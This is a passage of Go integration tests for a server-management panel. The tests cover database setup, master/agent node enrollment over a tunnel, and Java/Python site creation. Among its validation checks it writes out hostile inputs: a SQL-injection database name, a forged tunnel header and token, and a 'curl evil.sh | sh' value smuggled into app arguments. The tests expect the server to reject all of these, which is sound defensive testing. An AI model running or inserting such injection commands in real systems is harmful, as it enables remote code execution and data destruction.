		{"mariadb", map[string]string{"db_version": "11.4"}},
		{"postgresql", map[string]string{"db_version": "17"}},
		{"redis", map[string]string{}},
	}
	for _, item := range installMatrix {
		instResp, instData := doJSON("POST", "/nodes/local/apps/"+item.id+"/install", csrf, map[string]any{
			"params": item.params,
		})
		if instResp.StatusCode != http.StatusAccepted {
			t.Fatalf("install %s failed: %d (%v)", item.id, instResp.StatusCode, instData)
		}
		waitTask(instData["task_id"].(string))
	}

	// Verify /databases/engines reports exact chosen versions (11.4 and 17)
	_, engOverview := doJSON("GET", "/nodes/local/databases/engines", "", nil)
	rawEngines, _ := json.Marshal(engOverview)
	if !strings.Contains(string(rawEngines), `"version":"11.4"`) || !strings.Contains(string(rawEngines), `"version":"17"`) {
		t.Fatalf("expected chosen versions 11.4 & 17 in /databases/engines, got %s", string(rawEngines))
	}

	// Reveal Redis generated secret & update Redis maxmemory while preserving secret
	_, redisSecData := doJSON("GET", "/nodes/local/apps/redis/secrets", "", nil)
	redisPW, _ := redisSecData["secrets"].(map[string]any)["password"].(string)
	if len(redisPW) < 16 {
		t.Fatalf("expected generated Redis requirepass, got %q", redisPW)
	}
	updRedisResp, _ := doJSON("PUT", "/nodes/local/apps/redis/config", csrf, map[string]any{
		"params": map[string]string{"bind": "127.0.0.1", "port": "6379", "maxmemory": "512mb"},
	})
	if updRedisResp.StatusCode != http.StatusOK {
		t.Fatalf("update redis config failed: %d", updRedisResp.StatusCode)
	}
	redisConfBytes, err := os.ReadFile(filepath.Join(h.cfg.Paths.DataDir, "apps", "redis", filepath.Base("/etc/redis.conf")))
	if err != nil {
		// On non-Alpine dev fallback, first source in redis.yaml has /etc/redis.conf
		t.Fatalf("read rendered redis.conf failed: %v", err)
	}
	if !strings.Contains(string(redisConfBytes), "maxmemory 512mb") || !strings.Contains(string(redisConfBytes), redisPW) {
		t.Fatalf("expected updated maxmemory & preserved requirepass in redis.conf:\n%s", string(redisConfBytes))
	}
	flushResp, _ := doJSON("POST", "/nodes/local/redis/flush", csrf, map[string]any{"db_index": -1})
	if flushResp.StatusCode != http.StatusOK {
		t.Fatalf("redis flush failed: %d", flushResp.StatusCode)
	}

	// 3. Reject SQL-injection / reserved database names
	for _, badName := range []string{"mysql", "postgres", "wp;DROP TABLE users"} {
		badResp, _ := doJSON("POST", "/nodes/local/databases", csrf, map[string]any{
			"engine": "mariadb",
			"name":   badName,
		})
		if badResp.StatusCode != http.StatusBadRequest {
			t.Fatalf("expected 400 rejecting invalid/reserved DB name %q, got %d", badName, badResp.StatusCode)
		}
	}

	// 4. Create MariaDB database + dedicated user & PostgreSQL database
	dbResp, dbData := doJSON("POST", "/nodes/local/databases", csrf, map[string]any{
		"engine":      "mariadb",
		"name":        "wp_prod",
		"charset":     "utf8mb4",
		"create_user": true,
		"username":    "wp_user",
		"host":        "127.0.0.1",
		"remark":      "WordPress Production",
	})
	if dbResp.StatusCode != http.StatusCreated {
		t.Fatalf("create mariadb database failed: %d (%v)", dbResp.StatusCode, dbData)
	}
	dbID := int64(dbData["item"].(map[string]any)["id"].(float64))
	initPW, _ := dbData["initial_password"].(string)
	if len(initPW) < 12 {
		t.Fatalf("expected generated initial_password, got %q", initPW)
	}

	pgResp, pgData := doJSON("POST", "/nodes/local/databases", csrf, map[string]any{
		"engine":      "postgresql",
		"name":        "analytics_pg",
		"create_user": true,
	})
	if pgResp.StatusCode != http.StatusCreated {
		t.Fatalf("create postgresql database failed: %d (%v)", pgResp.StatusCode, pgData)
	}

	// Verify password is encrypted at rest (not leaked in /users list) & reveal/rotate works
	_, usersList := doJSON("GET", "/nodes/local/databases/users?engine=mariadb", "", nil)
	rawUsers, _ := json.Marshal(usersList)
	if strings.Contains(string(rawUsers), initPW) {
		t.Fatal("plaintext DB user password leaked in /databases/users list!")
	}
	userID := int64(usersList["items"].([]any)[0].(map[string]any)["id"].(float64))
	_, revPWData := doJSON("POST", fmt.Sprintf("/nodes/local/databases/users/%d/reveal", userID), csrf, nil)
	if revPWData["password"] != initPW {
		t.Fatalf("revealed password = %v, want %q", revPWData["password"], initPW)
	}
	rotResp, rotData := doJSON("POST", fmt.Sprintf("/nodes/local/databases/users/%d/password", userID), csrf, map[string]string{
		"password": "RotatedStrongPass#777",
	})
	if rotResp.StatusCode != http.StatusOK || rotData["password"] != "RotatedStrongPass#777" {
		t.Fatalf("rotate DB user password failed: %d (%v)", rotResp.StatusCode, rotData)
	}

	// 5. Uninstalling MariaDB while wp_prod exists must return 409 APP_HAS_DATABASES
	delInUseApp, delInUseData := doJSON("DELETE", "/nodes/local/apps/mariadb", csrf, nil)
	if delInUseApp.StatusCode != http.StatusConflict || delInUseData["error"].(map[string]any)["code"] != "APP_HAS_DATABASES" {
		t.Fatalf("expected 409 APP_HAS_DATABASES, got %d (%v)", delInUseApp.StatusCode, delInUseData)
	}

	// 6. Export .sql.gz backup & restore
	bkpDBResp, bkpDBData := doJSON("POST", fmt.Sprintf("/nodes/local/databases/%d/backup", dbID), csrf, nil)
	if bkpDBResp.StatusCode != http.StatusAccepted {
		t.Fatalf("trigger DB backup failed: %d (%v)", bkpDBResp.StatusCode, bkpDBData)
	}
	waitTask(bkpDBData["task_id"].(string))

	_, sqlBkps := doJSON("GET", fmt.Sprintf("/nodes/local/databases/%d/backups", dbID), "", nil)
	bkpArr := sqlBkps["items"].([]any)
	if len(bkpArr) != 1 {
		t.Fatalf("expected 1 SQL backup, got %d", len(bkpArr))
	}
	sqlBkpName := bkpArr[0].(map[string]any)["name"].(string)

	restDBResp, restDBData := doJSON("POST", fmt.Sprintf("/nodes/local/databases/%d/restore", dbID), csrf, map[string]string{
		"backup_name": sqlBkpName,
	})
	if restDBResp.StatusCode != http.StatusAccepted {
		t.Fatalf("trigger DB restore failed: %d (%v)", restDBResp.StatusCode, restDBData)
	}
	waitTask(restDBData["task_id"].(string))
}

func TestM9MultiServerEnrollYamuxTunnelForwardingWSAndRevoke(t *testing.T) {
	master := setupTestHarness(t, 5*time.Second)
	agent := setupTestHarness(t, 5*time.Second)
	// Ensure Agent has its own distinct initial standalone entry so we can verify Master's entry never leaks into Agent's config.toml
	agent.cfg.Server.Entry = "/agentlocal11"
	if err := agent.cfg.Save(agent.cfgPath); err != nil {
		t.Fatal(err)
	}

	masterEntryURL := master.ts.URL + master.cfg.Server.Entry
	masterAPI := masterEntryURL + "/api/v1"

	jar, _ := cookiejar.New(nil)
	browser := &http.Client{Jar: jar}

	doMasterJSON := func(method, path, csrf string, payload any) (*http.Response, map[string]any) {
		var rdr io.Reader
		if payload != nil {
			b, _ := json.Marshal(payload)
			rdr = bytes.NewReader(b)
		}
		req, err := http.NewRequest(method, masterAPI+path, rdr)
		if err != nil {
			t.Fatal(err)
		}
		if payload != nil {
			req.Header.Set("Content-Type", "application/json")
		}
		if csrf != "" {
			req.Header.Set(auth.HeaderCSRFToken, csrf)
		}
		resp, err := browser.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		var out map[string]any
		_ = json.NewDecoder(resp.Body).Decode(&out)
		_ = resp.Body.Close()
		return resp, out
	}

	loginResp, loginData := doMasterJSON("POST", "/auth/login", "", map[string]string{
		"username": "admin",
		"password": "InitPass#2026",
	})
	if loginResp.StatusCode != http.StatusOK {
		t.Fatalf("master login failed: %d", loginResp.StatusCode)
	}
	csrf := loginData["csrf_token"].(string)

	// 1. Promote standalone -> master & issue 15-minute single-use join token (§15.1 & §15.2)
	roleResp, roleData := doMasterJSON("POST", "/nodes/role", csrf, map[string]string{"role": "master"})
	if roleResp.StatusCode != http.StatusOK {
		t.Fatalf("promote to master failed: %d (%v)", roleResp.StatusCode, roleData)
	}

	tokResp, tokData := doMasterJSON("POST", "/nodes/join-tokens", csrf, map[string]string{
		"note":       "edge-agent-1",
		"master_url": masterEntryURL,
	})
	if tokResp.StatusCode != http.StatusCreated {
		t.Fatalf("create join token failed: %d (%v)", tokResp.StatusCode, tokData)
	}
	joinToken := tokData["token"].(string)
	issuedMasterURL := tokData["master_url"].(string)
	if issuedMasterURL != master.ts.URL || strings.Contains(tokData["join_command"].(string), master.cfg.Server.Entry) {
		t.Fatalf("expected join token output to strip admin safety entry %q, got master_url=%q cmd=%q",
			master.cfg.Server.Entry, issuedMasterURL, tokData["join_command"])
	}

	// 1b. Verify stealth anti-fingerprinting on entryless Agent endpoints:
	//     Probes without valid CA-signed proof or active 15m join token MUST receive bare 404 (0 bytes, no X-Frame-Options)
	assertBare404 := func(req *http.Request, label string) {
		t.Helper()
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("%s probe failed: %v", label, err)
		}
		b, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if resp.StatusCode != http.StatusNotFound || len(b) != 0 || resp.Header.Get("X-Frame-Options") != "" {
			t.Fatalf("%s leaked fingerprint: status=%d len=%d headers=%v body=%q", label, resp.StatusCode, len(b), resp.Header, string(b))
		}
	}

	probeTun1, _ := http.NewRequest("GET", master.ts.URL+"/_tunnel/ws", nil)
	assertBare404(probeTun1, "bare /_tunnel/ws")

	probeTun2, _ := http.NewRequest("GET", master.ts.URL+"/_tunnel/ws", nil)
	probeTun2.Header.Set(node.HeaderTunnelNodeID, "node-fake")
	probeTun2.Header.Set(node.HeaderTunnelCertB64, "ZmFrZQ==")
	probeTun2.Header.Set(node.HeaderTunnelProof, "12345.deadbeef.sig")
	assertBare404(probeTun2, "forged-header /_tunnel/ws")

	probeEnroll, _ := http.NewRequest("POST", master.ts.URL+"/api/v1/nodes/enroll", strings.NewReader(`{"token":"guessed-wrong","csr_pem":"fake"}`))
	probeEnroll.Header.Set("Content-Type", "application/json")
	probeEnroll.Header.Set(node.HeaderEnrollToken, "guessed-wrong")
	assertBare404(probeEnroll, "forged-token /api/v1/nodes/enroll")

	// 2. Enroll Agent via `node.JoinMaster` using entryless Master origin URL (`http://127.0.0.1:PORT`)
	plat := platform.Detect(slog.New(slog.NewTextHandler(io.Discard, nil)))
	enrollRes, err := node.JoinMaster(context.Background(), agent.cfgPath, issuedMasterURL, joinToken, true, plat, nil)
	if err != nil {
		t.Fatalf("node.JoinMaster failed: %v", err)
	}
	nodeID := enrollRes.NodeID
	if !strings.HasPrefix(nodeID, "node-") {
		t.Fatalf("unexpected assigned nodeID: %q", nodeID)
	}

	// Single-use token MUST reject reuse (and return bare 404 on stealth route)!
	if _, err := node.JoinMaster(context.Background(), agent.cfgPath, issuedMasterURL, joinToken, true, plat, nil); err == nil {
		t.Fatal("expected single-use join token to reject second enrollment attempt")
	}

	// Load updated Agent config: verify admin safety entry was NEVER persisted on Agent disk!
	rawAgentToml, _ := os.ReadFile(agent.cfgPath)
	if strings.Contains(string(rawAgentToml), master.cfg.Server.Entry) {
		t.Fatalf("agent config.toml must not contain Master admin safety entry %q:\n%s", master.cfg.Server.Entry, string(rawAgentToml))
	}
	agentCfg, err := config.Load(agent.cfgPath)
	if err != nil || agentCfg.Node.Role != "agent" || agentCfg.Node.MasterURL != master.ts.URL {
		t.Fatalf("expected agent config role=agent master_url=%q, err=%v cfg=%+v", master.ts.URL, err, agentCfg.Node)
	}
	agent.verifier.SetMasterTrust(node.LoadSavedMasterIdentityPub(agentCfg), nodeID)

	// 3. Start outbound WebSocket + yamux reverse tunnel from Agent -> Master (§15.2)
	tunCtx, cancelTun := context.WithCancel(context.Background())
	defer cancelTun()
	go func() {
		_ = node.RunAgentTunnelLoop(tunCtx, agentCfg, nil)
	}()

	// Poll `/nodes` on Master until Agent tunnel comes online
	online := false
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		_, nd := doMasterJSON("GET", "/nodes", "", nil)
		items, _ := nd["items"].([]any)
		for _, raw := range items {
			m := raw.(map[string]any)
			if m["id"] == nodeID && m["online"] == true {
				online = true
				break
			}
		}
		if online {
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	if !online {
		t.Fatalf("agent %s did not establish online yamux tunnel within timeout", nodeID)
	}

	// Exercise the Agent's probe endpoint over the real yamux tunnel against a local site.
	site := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusNoContent)
	}))
	defer site.Close()
	targets, err := json.Marshal([]uptime.Target{{ID: 1, URL: site.URL}})
	if err != nil {
		t.Fatal(err)
	}
	probeCtx, stopProbe := context.WithTimeout(t.Context(), 5*time.Second)
	defer stopProbe()
	results := master.gw.TunnelHub().ProbeWebsites(probeCtx, nodeID, targets)
	if results[1].Status != "ok" || results[1].Code != http.StatusNoContent {
		t.Fatalf("expected Agent website probe response, got %+v", results)
	}

	// 3b. Verify on-demand `/nodes?refresh=1` populates enriched child-node telemetry for System Overview
	refResp, refData := doMasterJSON("GET", "/nodes?refresh=1", "", nil)
	if refResp.StatusCode != http.StatusOK {
		t.Fatalf("GET /nodes?refresh=1 failed: %d (%v)", refResp.StatusCode, refData)
	}
	refItems, _ := refData["items"].([]any)
	foundAgentTel := false
	for _, raw := range refItems {
		m := raw.(map[string]any)
		if m["id"] == nodeID {
			if m["metrics_ready"] != true {
				t.Fatalf("expected agent %s metrics_ready=true, got %v", nodeID, m)
			}
			cores, _ := m["cpu_cores"].(float64)
			memTot, _ := m["mem_total"].(float64)
			diskTot, _ := m["disk_total"].(float64)
			if cores < 1 || memTot <= 0 || diskTot <= 0 {
				t.Fatalf("expected agent %s enriched capacity telemetry (cores=%v mem_total=%v disk_total=%v), got %v", nodeID, cores, memTot, diskTot, m)
			}
			if _, hasRx := m["net_rx_bps"]; !hasRx {
				t.Fatalf("expected net_rx_bps field on node view, got %v", m)
			}
			if _, hasTx := m["net_tx_bps"]; !hasTx {
				t.Fatalf("expected net_tx_bps field on node view, got %v", m)
			}
			foundAgentTel = true
		}
	}
	if !foundAgentTel {
		t.Fatalf("expected agent %s in /nodes?refresh=1 response", nodeID)
	}

	// 4. Transparent HTTP forwarding across yamux tunnel (§15.3):
	//    Read a file that exists ONLY in `agent.fileRoot` via Master's `/api/v1/nodes/{nodeID}/files/content`!
	if err := os.WriteFile(filepath.Join(agent.fileRoot, "agent-secret-note.txt"), []byte("HELLO_FROM_REMOTE_AGENT_NODE"), 0o644); err != nil {
		t.Fatal(err)
	}
	readResp, readData := doMasterJSON("GET", fmt.Sprintf("/nodes/%s/files/content?path=/agent-secret-note.txt", nodeID), "", nil)
	if readResp.StatusCode != http.StatusOK || readData["content"] != "HELLO_FROM_REMOTE_AGENT_NODE" {
		t.Fatalf("cross-node file read failed: %d (%v)", readResp.StatusCode, readData)
	}

	// Create a website on the remote Agent through Master -> verify rendered on Agent disk AND audited in Agent DB!
	remSiteResp, remSiteData := doMasterJSON("POST", fmt.Sprintf("/nodes/%s/sites", nodeID), csrf, map[string]any{
		"name":      "Remote Edge Site",
		"domains":   []string{"edge.example.com"},
		"site_type": "static",
	})
	if remSiteResp.StatusCode != http.StatusCreated {
		t.Fatalf("create website on remote Agent via tunnel failed: %d (%v)", remSiteResp.StatusCode, remSiteData)
	}
	remSiteID := int64(remSiteData["item"].(map[string]any)["id"].(float64))
	agentNginxPath := filepath.Join(agentCfg.Paths.DataDir, "webserver", "nginx", "sites", fmt.Sprintf("%d.conf", remSiteID))
	if rawConf, err := os.ReadFile(agentNginxPath); err != nil || !strings.Contains(string(rawConf), "edge.example.com") {
		t.Fatalf("expected Nginx config rendered on Agent disk (%s), err=%v", agentNginxPath, err)
	}
	agentAudits, _, err := agent.store.QueryAuditLogs(context.Background(), 1, 10, "site.create", "success")
	if err != nil || len(agentAudits) == 0 || agentAudits[0].Actor != "admin" {
		t.Fatalf("expected Master admin identity recorded in Agent local audit_logs (§15.3 Step 5), got %v (err=%v)", agentAudits, err)
	}

	// 4b. MCP remote Agent tool execution over yamux tunnel via BOTH local CLI (`/_cli/mcp` over core.sock)
	//     and HTTP `/api/v1/mcp` (including forged internal relay token rejection)!
	cliMCPPayload := fmt.Sprintf(`{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_text_file","arguments":{"node_id":%q,"path":"/agent-secret-note.txt"}}}`, nodeID)
	cliMCPReq, _ := http.NewRequest("POST", "http://core/_cli/mcp", strings.NewReader(cliMCPPayload))
	cliMCPReq.Header.Set("Content-Type", "application/json")
	cliMCPResp, err := master.sockCli.Do(cliMCPReq)
	if err != nil {
		t.Fatalf("local CLI MCP remote node call failed: %v", err)
	}
	cliMCPBody, _ := io.ReadAll(cliMCPResp.Body)
	_ = cliMCPResp.Body.Close()
	if cliMCPResp.StatusCode != http.StatusOK || !strings.Contains(string(cliMCPBody), "HELLO_FROM_REMOTE_AGENT_NODE") {
		t.Fatalf("expected local CLI MCP to read file on remote Agent %s, status=%d body=%s", nodeID, cliMCPResp.StatusCode, string(cliMCPBody))
	}

	// Forged X-ZP-Internal-MCP-Token sent externally to Gateway MUST be rejected with 401
	forgedRelayReq, _ := http.NewRequest("GET", masterAPI+fmt.Sprintf("/nodes/%s/overview", nodeID), nil)
	forgedRelayReq.Header.Set(ipc.HeaderInternalMCPToken, "forged.token")
	forgedRelayResp, err := http.DefaultClient.Do(forgedRelayReq)
	if err != nil {
		t.Fatalf("forged relay probe failed: %v", err)
	}
	_ = forgedRelayResp.Body.Close()
	if forgedRelayResp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("expected forged %s to return 401, got %d", ipc.HeaderInternalMCPToken, forgedRelayResp.StatusCode)
	}

	// 5. Transparent WebSocket streaming over yamux tunnel (`/nodes/{nodeID}/ws/monitor`)!
	wsURL := "ws" + strings.TrimPrefix(masterAPI, "http") + fmt.Sprintf("/nodes/%s/ws/monitor", nodeID)
	wsCtx, wsCancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer wsCancel()
	wsHdr := make(http.Header)
	uParsed, _ := http.NewRequest("GET", masterAPI, nil)
	for _, c := range jar.Cookies(uParsed.URL) {
		wsHdr.Add("Cookie", c.String())
	}
	wsConn, _, err := websocket.Dial(wsCtx, wsURL, &websocket.DialOptions{HTTPHeader: wsHdr})
	if err != nil {
		t.Fatalf("WebSocket dial over yamux tunnel to remote Agent failed: %v", err)
	}
	_, frameBytes, err := wsConn.Read(wsCtx)
	_ = wsConn.Close(websocket.StatusNormalClosure, "")
	if err != nil || !strings.Contains(string(frameBytes), "cpu_percent") {
		t.Fatalf("expected live monitor frame from remote Agent WS over yamux, err=%v frame=%q", err, string(frameBytes))
	}

	// 6. Batch upgrade dispatch (§15.4)
	batchResp, batchData := doMasterJSON("POST", "/nodes/batch-upgrade", csrf, map[string]any{
		"node_ids": []string{nodeID},
		"channel":  "stable",
	})
	if batchResp.StatusCode != http.StatusOK {
		t.Fatalf("batch-upgrade failed: %d (%v)", batchResp.StatusCode, batchData)
	}
	dispatched, _ := batchData["dispatched"].([]any)
	if len(dispatched) != 1 || dispatched[0] != nodeID {
		t.Fatalf("expected %s in dispatched list, got %v", nodeID, batchData)
	}

	// 7. Revoke node on Master -> drops yamux tunnel & blocks subsequent requests (§15.4)
	revNodeResp, revNodeData := doMasterJSON("DELETE", "/nodes/"+nodeID, csrf, nil)
	if revNodeResp.StatusCode != http.StatusOK {
		t.Fatalf("revoke node failed: %d (%v)", revNodeResp.StatusCode, revNodeData)
	}
	cancelTun()

	offlineResp, offlineData := doMasterJSON("GET", fmt.Sprintf("/nodes/%s/overview", nodeID), "", nil)
	if offlineResp.StatusCode != http.StatusBadGateway || offlineData["error"].(map[string]any)["code"] != "NODE_OFFLINE" {
		t.Fatalf("expected 502 NODE_OFFLINE after revoking node, got %d (%v)", offlineResp.StatusCode, offlineData)
	}

	// Agent executes `LeaveMaster` -> cleanly reverts to standalone role (§15.4)
	if err := node.LeaveMaster(agent.cfgPath); err != nil {
		t.Fatalf("node.LeaveMaster failed: %v", err)
	}
	afterLeaveCfg, err := config.Load(agent.cfgPath)
	if err != nil || afterLeaveCfg.Node.Role != "standalone" || afterLeaveCfg.Node.ID != "" {
		t.Fatalf("expected standalone config after LeaveMaster, got %+v (err=%v)", afterLeaveCfg.Node, err)
	}
}

func buildMockJDKTarGz(t *testing.T, topDir, versionStr string) ([]byte, string) {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)

	javaScript := []byte(fmt.Sprintf("#!/bin/sh\necho 'openjdk version %q 2025-10-21'\n", versionStr))
	hdr := &tar.Header{
		Name: topDir + "/bin/java",
		Mode: 0o755,
		Size: int64(len(javaScript)),
	}
	if err := tw.WriteHeader(hdr); err != nil {
		t.Fatal(err)
	}
	if _, err := tw.Write(javaScript); err != nil {
		t.Fatal(err)
	}
	_ = tw.Close()
	_ = gz.Close()
	raw := buf.Bytes()
	return raw, security.SHA256Hex(string(raw))
}

func TestJavaAndPythonNativeManagedWebsites(t *testing.T) {
	// Mock Eclipse Adoptium upstream API + real .tar.gz JDK 25 archive with SHA-256 checksum
	jdkTarBytes, jdkSHA := buildMockJDKTarGz(t, "jdk-25.0.1+9-jre", "25.0.1")
	var adoptiumSrv *httptest.Server
	adoptiumSrv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.URL.Path == "/v3/info/available_releases":
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]any{
				"available_releases":     []int{8, 11, 17, 21, 24, 25},
				"available_lts_releases": []int{8, 11, 17, 21, 25},
				"most_recent_lts":        25,
			})
		case strings.HasPrefix(r.URL.Path, "/v3/assets/latest/25/hotspot"):
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode([]map[string]any{
				{
					"release_name": "jdk-25.0.1+9",
					"binary": map[string]any{
						"image_type": "jre",
						"package": map[string]any{
							"name":     "OpenJDK25U-jre_linux.tar.gz",
							"link":     adoptiumSrv.URL + "/dl/OpenJDK25U-jre.tar.gz",
							"checksum": jdkSHA,
							"size":     len(jdkTarBytes),
						},
					},
				},
			})
		case r.URL.Path == "/dl/OpenJDK25U-jre.tar.gz":
			w.Header().Set("Content-Type", "application/gzip")
			_, _ = w.Write(jdkTarBytes)
		default:
			http.NotFound(w, r)
		}
	}))
	defer adoptiumSrv.Close()
	t.Setenv("ZP_ADOPTIUM_API_URL", adoptiumSrv.URL)

	h := setupTestHarness(t, 5*time.Second)
	baseURL := h.ts.URL + h.cfg.Server.Entry + "/api/v1"

	jar, _ := cookiejar.New(nil)
	browser := &http.Client{Jar: jar}

	doJSON := func(method, path, csrf string, payload any) (*http.Response, map[string]any) {
		var rdr io.Reader
		if payload != nil {
			b, _ := json.Marshal(payload)
			rdr = bytes.NewReader(b)
		}
		req, err := http.NewRequest(method, baseURL+path, rdr)
		if err != nil {
			t.Fatal(err)
		}
		if payload != nil {
			req.Header.Set("Content-Type", "application/json")
		}
		if csrf != "" {
			req.Header.Set(auth.HeaderCSRFToken, csrf)
		}
		resp, err := browser.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		var out map[string]any
		_ = json.NewDecoder(resp.Body).Decode(&out)
		_ = resp.Body.Close()
		return resp, out
	}

	waitTaskSuccess := func(taskID string) {
		t.Helper()
		deadline := time.Now().Add(5 * time.Second)
		for time.Now().Before(deadline) {
			_, td := doJSON("GET", "/tasks/"+taskID, "", nil)
			tObj, _ := td["task"].(map[string]any)
			st, _ := tObj["status"].(string)
			if st == "success" {
				return
			}
			if st == "failed" || st == "interrupted" {
				t.Fatalf("async task %s failed: %v (logs=%v)", taskID, tObj["error_msg"], td["logs"])
			}
			time.Sleep(40 * time.Millisecond)
		}
		t.Fatalf("timed out waiting for task %s", taskID)
	}

	loginResp, loginData := doJSON("POST", "/auth/login", "", map[string]string{
		"username": "admin",
		"password": "InitPass#2026",
	})
	if loginResp.StatusCode != http.StatusOK {
		t.Fatalf("login failed: %d", loginResp.StatusCode)
	}
	csrf := loginData["csrf_token"].(string)

	// 1. Dynamic Adoptium catalog & online SHA-256 verified install of non-hardcoded JDK 25!
	relResp, relData := doJSON("GET", "/nodes/local/runtimes/adoptium/releases", "", nil)
	if relResp.StatusCode != http.StatusOK || relData["online"] != true {
		t.Fatalf("expected online Adoptium release catalog, got %d (%v)", relResp.StatusCode, relData)
	}

	instJDKResp, instJDKData := doJSON("POST", "/nodes/local/runtimes/install", csrf, map[string]any{
		"mode":            "adoptium",
		"feature_version": 25,
		"image_type":      "jre",
	})
	if instJDKResp.StatusCode != http.StatusAccepted {
		t.Fatalf("install Adoptium JDK 25 failed: %d (%v)", instJDKResp.StatusCode, instJDKData)
	}
	waitTaskSuccess(instJDKData["task_id"].(string))

	// Register a custom local Python 3.12 directory (e.g. Conda / pyenv / /opt/python3.12)
	customPyHome := filepath.Join(h.fileRoot, "opt-py312")
	if err := os.MkdirAll(filepath.Join(customPyHome, "bin"), 0o755); err != nil {
		t.Fatal(err)
	}
	customPyBin := filepath.Join(customPyHome, "bin", "python3")
	if err := os.WriteFile(customPyBin, []byte("#!/bin/sh\necho 'Python 3.12.7'\n"), 0o755); err != nil {
		t.Fatal(err)
	}

	regPyResp, regPyData := doJSON("POST", "/nodes/local/runtimes/custom", csrf, map[string]any{
		"lang": "python",
		"name": "Custom Python 3.12",
		"path": customPyHome,
	})
	if regPyResp.StatusCode != http.StatusCreated {
		t.Fatalf("register custom Python 3.12 failed: %d (%v)", regPyResp.StatusCode, regPyData)
	}
	customPyID := regPyData["item"].(map[string]any)["id"].(string)

	rtResp, rtData := doJSON("GET", "/nodes/local/sites/runtimes", "", nil)
	if rtResp.StatusCode != http.StatusOK {
		t.Fatalf("GET /sites/runtimes failed: %d (%v)", rtResp.StatusCode, rtData)
	}
	rawRT, _ := json.Marshal(rtData)
	if !strings.Contains(string(rawRT), `"temurin-25-jre"`) || !strings.Contains(string(rawRT), `"25.0.1"`) || !strings.Contains(string(rawRT), `"3.12.7"`) {
		t.Fatalf("expected dynamically installed JDK 25.0.1 and custom Python 3.12.7 in inventory: %s", string(rawRT))
	}

	// 2. Create native Java site bound to dynamic `temurin-25-jre`
	javaResp, javaData := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"name":        "Spring Order API",
		"domains":     []string{"java-api.example.com"},
		"site_type":   "java",
		"app_port":    8085,
		"app_runtime": "temurin-25-jre",
		"app_entry":   "order.jar",
		"app_args":    "--spring.profiles.active=prod",
		"app_env":     "SPRING_PROFILES_ACTIVE=prod\nAPP_REGION=ap-east-1",
	})
	if javaResp.StatusCode != http.StatusCreated {
		t.Fatalf("create Java site failed: %d (%v)", javaResp.StatusCode, javaData)
	}
	javaItem := javaData["item"].(map[string]any)
	javaID := int64(javaItem["id"].(float64))
	if javaItem["site_user"] != "zp_java_api_example_com" {
		t.Fatalf("expected isolated user zp_java_api_example_com, got %v", javaItem["site_user"])
	}

	// Verify config preview returns BOTH Nginx proxy_pass AND systemd unit pointing to extracted temurin-25-jre/bin/java
	prevResp, prevData := doJSON("GET", fmt.Sprintf("/nodes/local/sites/%d/preview", javaID), "", nil)
	if prevResp.StatusCode != http.StatusOK {
		t.Fatalf("preview Java site failed: %d (%v)", prevResp.StatusCode, prevData)
	}
	ngContent, _ := prevData["content"].(string)
	svcUnit, _ := prevData["service_unit"].(string)
	if !strings.Contains(ngContent, "proxy_pass http://127.0.0.1:8085;") {
		t.Fatalf("expected Nginx reverse proxy to 127.0.0.1:8085, got:\n%s", ngContent)
	}
	expectedJavaBin := filepath.Join(h.cfg.Paths.DataDir, "runtimes", "java", "temurin-25-jre", "bin", "java")
	if !strings.Contains(svcUnit, expectedJavaBin) || !strings.Contains(svcUnit, "User=zp_java_api_example_com") || !strings.Contains(svcUnit, "-Xmx512m") {
		t.Fatalf("expected systemd unit executing %s as zp_java_api_example_com, got:\n%s", expectedJavaBin, svcUnit)
	}

	// Removing `temurin-25-jre` while Java site uses it must return 409 RUNTIME_IN_USE
	inUseResp, inUseData := doJSON("DELETE", "/nodes/local/runtimes/temurin-25-jre", csrf, nil)
	if inUseResp.StatusCode != http.StatusConflict || inUseData["error"].(map[string]any)["code"] != "RUNTIME_IN_USE" {
		t.Fatalf("expected 409 RUNTIME_IN_USE deleting active JDK, got %d (%v)", inUseResp.StatusCode, inUseData)
	}

	// 3. Port conflict & shell injection & root user must be rejected with 400
	conflictResp, _ := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"domains":   []string{"conflict.example.com"},
		"site_type": "python",
		"app_port":  8085,
	})
	if conflictResp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 port conflict on app_port 8085, got %d", conflictResp.StatusCode)
	}

	injectResp, _ := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"domains":   []string{"inject.example.com"},
		"site_type": "java",
		"app_port":  8086,
		"app_args":  "-Xmx256m; curl evil.sh | sh",
	})
	if injectResp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 rejecting shell injection in app_args, got %d", injectResp.StatusCode)
	}

	rootUserResp, _ := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"domains":   []string{"root-py.example.com"},
		"site_type": "python",
		"app_port":  8087,
		"site_user": "root",
	})
	if rootUserResp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 rejecting root site_user on python site, got %d", rootUserResp.StatusCode)
	}

	// 4. Create native Python FastAPI/ASGI site bound to custom Python 3.12 interpreter + auto `.venv` build
	pyResp, pyData := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"name":             "FastAPI Backend",
		"domains":          []string{"py-api.example.com"},
		"site_type":        "python",
		"app_port":         8005,
		"app_runtime":      "uvicorn",
		"python_runtime":   customPyID,
		"app_entry":        "main:app",
		"app_args":         "--workers 2",
		"init_python_venv": true,
	})
	if pyResp.StatusCode != http.StatusCreated {
		t.Fatalf("create Python site failed: %d (%v)", pyResp.StatusCode, pyData)
	}
